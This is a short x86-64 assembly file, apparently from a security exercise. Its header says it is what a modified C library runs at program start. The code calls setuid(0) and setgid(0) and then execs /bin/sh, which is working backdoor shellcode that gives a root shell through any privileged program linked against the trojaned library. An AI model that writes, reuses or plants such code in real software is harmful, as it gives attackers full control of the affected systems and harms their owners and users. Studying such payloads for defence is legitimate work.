/*
 * @file shell.S
 * @brief What the changed C library does at the start of a program: becomes root for good and executes a shell.
 * @author Santiago Caicedo
 */
	.text
	xor %edi, %edi
	mov $105, %eax		/* setuid(0) */
	syscall
	xor %edi, %edi
	mov $106, %eax		/* setgid(0) */
	syscall
	xor %edx, %edx
	push %rdx
	lea name(%rip), %rdi
	push %rdi
	mov %rsp, %rsi
	mov $59, %eax		/* execve("/bin/sh", {"/bin/sh"}, NULL) */
	syscall
name:	.asciz "/bin/sh"
